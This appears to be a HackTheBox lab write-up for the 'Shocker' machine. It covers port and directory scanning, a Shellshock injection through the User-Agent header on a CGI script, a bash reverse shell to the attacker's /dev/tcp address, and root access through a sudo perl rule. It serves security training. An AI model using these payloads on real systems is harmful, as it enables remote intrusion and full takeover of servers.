---
description: >-
  Shocker HackTheBox Easy Linux machine writeup covering ShellShock Attack (User-Agent) and abusing Sudoers Privilege (Perl), with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Shocker HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/Shocker" %}

{% hint style="warning" %}
**Skills:**

* ShellShock Attack (User-Agent)
* Abusing Sudoers Privilege (Perl)
{% endhint %}

## Reconnaissance

**Creation of the workspace:**

We will establish our workspace by creating three folders to store important content, exploits and reconnaissance results using Nmap.

<figure><img src="../../../.gitbook/assets/{1C430D9A-27F2-456F-9DBE-AC430ABF1E3D}.png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Checking the VPN connection to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (918).png" alt="" width="563"><figcaption></figcaption></figure>

**Searching for open ports with Nmap:**

Exploring open ports and exporting to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -n -Pn -sS -vvv --min-rate 5000 10.10.10.56 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{B6D4D233-0C4D-4B4F-96FF-75065F290B7A}.png" alt="" width="563"><figcaption></figcaption></figure>

**Scanning open ports with extractPorts:**

Using the extractPorts function to synthetically display open ports and copy them to the clipboard (80.2222)

<figure><img src="../../../.gitbook/assets/{58613390-EFD2-490E-B144-64A5B595CD40}.png" alt="" width="563"><figcaption></figcaption></figure>

Port version scan with Nmap:

Using Nmap to scan the port version and extract the information into the "targeted" file:

```bash
nmap -sCV -p80,2222 10.10.10.56 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (919).png" alt=""><figcaption></figcaption></figure>

### Port 80 - HTTP

<figure><img src="../../../.gitbook/assets/image (920).png" alt=""><figcaption></figcaption></figure>

#### Enumeration of directories

We use **WFuzz** to identify accessible directories:

```bash
wfuzz -c -t 200 --hc=404 -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt http://10.10.10.56/FUZZ/ | grep -v "#"
```

<figure><img src="../../../.gitbook/assets/image (921).png" alt=""><figcaption></figcaption></figure>

This reveals the **cgi-bin** directory, often associated with exploitable scripts.

## Vulnerability ShellShock

#### Search for exploitable files

We filter for files with extensions like `.sh`, `.pl`, or `.cgi`:

```bash
wfuzz -c -t 200 --hc=404,403 -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -z list,sh-pl-cgi http://10.10.10.56/cgi-bin/FUZZ.FUZ2Z
```

The **user.sh** file is identified. This script appears dynamic and may be vulnerable.

<figure><img src="../../../.gitbook/assets/image (922).png" alt=""><figcaption></figcaption></figure>

#### Vulnerability detection

We use the following Nmap script to test the vulnerability:

```bash
nmap --script http-shellshock --script-args uri=/cgi-bin/user.sh -p80 10.10.10.56
```

The scan confirms that the **user.sh** file is vulnerable to ShellShock.

<figure><img src="../../../.gitbook/assets/image (924).png" alt=""><figcaption></figcaption></figure>

#### Order fulfillment

To test command execution, we use **curl** with a malicious User-Agent:

```bash
curl -s -X GET "http://10.10.10.56/cgi-bin/user.sh" -H "User-Agent: () { :; }; echo; /usr/bin/whoami"
```

Cela retourne le nom de l'utilisateur actif.

<figure><img src="../../../.gitbook/assets/image (925).png" alt=""><figcaption></figcaption></figure>

#### Reverse Shell

To get a reverse shell:

1. Listen on port 443:

```bash
nc -nlvp 443
```

2. Injectez le payload suivant :

{% code overflow="wrap" %}
```bash
-H "User-Agent: () { :; }; echo; /bin/bash -c '/bin/bash -i >& /dev/tcp/10.10.14.7/443 0>&1'"
```
{% endcode %}

```bash
curl -s -X GET "http://10.10.10.56/cgi-bin/user.sh" -H "User-Agent: () { :; }; echo; /bin/bash -c '/bin/bash -i >& /dev/tcp/10.10.14.7/443 0>&1'"
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (926).png" alt=""><figcaption></figcaption></figure></div>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (927).png" alt="" width="563"><figcaption></figcaption></figure>

## Privilege Escalation

### Sudoers - Perl

When analyzing **Sudoers** rights, we notice that the user has permission to execute `perl` as **root**. This can be verified with the following command:

```bash
sudo -l 
```

<figure><img src="../../../.gitbook/assets/{C9C8788B-FA82-4310-8975-BB72BD892772}.png" alt=""><figcaption></figcaption></figure>

#### Exploitation

To exploit this configuration and obtain a shell with root privileges, simply inject the following command:

{% embed url="https://gtfobins.github.io/gtfobins/perl/#sudo" %}

```bash
sudo /usr/bin/perl -e 'exec "/bin/sh";'
```

<figure><img src="../../../.gitbook/assets/image (928).png" alt="" width="563"><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (929).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{432DFD2D-D92E-4AE4-9971-EF602F58FA92}.png" alt="" width="521"><figcaption></figcaption></figure>
